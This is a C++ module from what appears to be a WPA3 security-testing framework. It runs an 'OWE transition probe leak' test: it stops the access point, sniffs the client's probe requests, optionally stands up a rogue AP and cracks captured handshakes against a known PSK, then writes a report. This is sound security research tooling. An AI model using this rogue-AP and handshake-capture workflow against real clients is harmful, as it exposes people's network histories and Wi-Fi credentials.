#include "attacks/downgrade/owe_trans.h"
#include <atomic>
#include <chrono>
#include <optional>
#include <thread>
#include <variant>
#include <nlohmann/json.hpp>

#include "interrupt.h"
#include "attacks/components/setup_connections.h"
#include "attacks/components/sniffer_helper.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "logger/log_util.h"
#include "logger/report.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/radiotap_defs.h"
#include "observer/tshark_wrapper.h"

namespace wpa3_tester::owe_trans{
using namespace std;
using namespace filesystem;
using namespace chrono;
using nlohmann::json;

void setup_attack(RunStatus &rs){
	components::client_ap_setup(rs, false);
}

void run_attack(RunStatus &rs){
	const auto &att_cfg = rs.config().at("attack_config");
	const int probe_wait_time = att_cfg.value("probe_wait_time", 30);

	const string sta_mac_str = rs.get_actor("client").get(SK::mac);
	const string attacker_iface = rs.get_actor("attacker").get(SK::iface);

	rs.start_observers();

	log(LogLevel::INFO, "Stopping AP - waiting for client probe requests");
	components::setup_rogue_ap(rs);
	components::stop_AP(rs, "ap");

	atomic broadcast_probe_count{0};
	atomic ssid_probe_count{0};
	atomic stop_sniff{false};

	const MonitorSocket sniffer(attacker_iface, rs.get_actor("attacker")[SK::netns]);
	sniffer.set_filter("wlan type mgt subtype probe-req and wlan src " + sta_mac_str);

	thread sniff_thread([&]{
		while(!stop_sniff.load() && !g_interrupted) {
			components::poll_sniffer<monostate>(
				sniffer.get_pcap_handle(),
				chrono::milliseconds(100),
				[&](const frame_raw_t &raw) -> optional<monostate> {
					const uint16_t rt_len = radiotap::get_rt_len(raw);
					if(raw.size() < static_cast<size_t>(rt_len) + sizeof(dot11::MgmtHdr)) return nullopt;
					const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
					if(hdr->type() != dot11::TYPE_MGMT || hdr->subtype() != dot11::MGMT_PROBE_REQ) return nullopt;
					const uint8_t *ies = raw.data() + rt_len + sizeof(dot11::MgmtHdr);
					const size_t ies_len = raw.size() - rt_len - sizeof(dot11::MgmtHdr);
					if(dot11::find_ie(ies, ies_len, dot11::IE_SSID).empty()) {
						log(LogLevel::INFO, "Broadcast probe req (count: {})", ++broadcast_probe_count);
					} else {
						log(LogLevel::INFO, "SSID probe req (count: {})", ++ssid_probe_count);
					}
					return nullopt;
				});
		}
	});

	interruptible_sleep(seconds(probe_wait_time));
	stop_sniff.store(true);
	sniff_thread.join();

	log(LogLevel::INFO, "Probe requests: {} broadcast, {} SSID", broadcast_probe_count.load(), ssid_probe_count.load());
	rs.process_manager.stop_all();
}

void stats_attack(const RunStatus &rs){
	G_elms elements;

	rs.log_events(elements, {DISCONNECT, CONNECT, TESTER_TAGS});

	rs.log_events(elements,{{"client", "CTRL-EVENT-SCAN-STARTED", "SCAN", "orange"}});

	observer::tshark::pcap_events(rs, elements, {
		{"attacker", "wlan.fc.type_subtype == 4 and wlan.ssid == \"\"", "ProbeBC", "blue"},
		{"attacker", "wlan.fc.type_subtype == 4 and wlan.ssid != \"\"", "ProbeSSID", "cyan"},
	});

	optional<hostapd::CrackResult> crack_result;
	if(rs.actor("rogue_ap")){
		elements.push_back(make_unique<EventLines>(get_time_logs(rs, "rogue_ap", "Captured a WPA"), "MANA", "black"));

		const string psk = hostapd::get_password(rs, "client");
		if(!psk.empty()) crack_result = hostapd::crack_pmk_hashes(rs.run_folder() / "captured_hashes.txt", psk);
	}

	const auto bc_times = observer::tshark::get_tshark_events(rs, "attacker",
		"wlan.fc.type_subtype == 4 and wlan.ssid == \"\"", "ProbeBC");
	const auto ssid_times = observer::tshark::get_tshark_events(rs, "attacker",
		"wlan.fc.type_subtype == 4 and wlan.ssid != \"\"", "ProbeSSID");
	const int broadcast_probe_count = static_cast<int>(bc_times.size());
	const int ssid_probe_count = static_cast<int>(ssid_times.size());

	const auto disc_times = get_time_logs(rs, "client", "CTRL-EVENT-DISCONNECTED");
	const bool disconnected = !disc_times.empty();

	const path client_graph = observer::tshark::tshark_graph(rs, "client", elements);
	const path attacker_graph = observer::tshark::tshark_graph(rs, "attacker", elements);

	report::ReportGuard report(rs.run_folder());
	if(!report) return;

	report << "# OWE Transition Probe Leak\n\n";
	report << "After stopping the OWE AP, a client with autoconnect will emit probe requests "
			"to rediscover the network, potentially revealing its preferred SSID list.\n\n";
	report::attack_config_table(report, rs);
	report::attack_mapping_table(report, rs);
	report << "## Results\n\n";
	report << "| Metric | Value |\n|--------|-------|\n";
	report << "| Client disconnected | " << disconnected << " |\n";
	report << "| Broadcast probe requests | " << broadcast_probe_count << " |\n";
	report << "| SSID probe requests | " << ssid_probe_count << " |\n";
	report << "| Vulnerable (probes sent) | " << (broadcast_probe_count + ssid_probe_count > 0) << " |\n\n";
	if(crack_result.has_value()){
		report << "## Credential Capture \n";
		report << "Each captured handshake was verified against the known PSK.\n\n";
		report << "| Metric | Value |\n|--------|-------|\n";
		report << "| Captured handshakes | " << crack_result->total << " |\n";
		report << "| Successfully cracked | " << crack_result->cracked << " |\n\n";
	}
	report << "### Traffic\n";
	report << "### Client\n";
	report << "![Client graph](" << client_graph << ")\n\n";
	report << "### Attacker (probe capture)\n";
	report << "![Attacker graph](" << attacker_graph << ")\n\n";
	if(rs.actor("rogue_ap")){
		const path rogue_graph = observer::tshark::tshark_graph(rs, "rogue_ap", elements);
		report << "### Rogue AP\n";
		report << "![Rogue AP graph](" << rogue_graph << ")\n\n";
	}
	report << "---\n";

	const json result = {
		{"disconnected", disconnected},
		{"broadcast_probe_count", broadcast_probe_count},
		{"ssid_probe_count", ssid_probe_count}
	};
	rs.save_result(result);
}
}
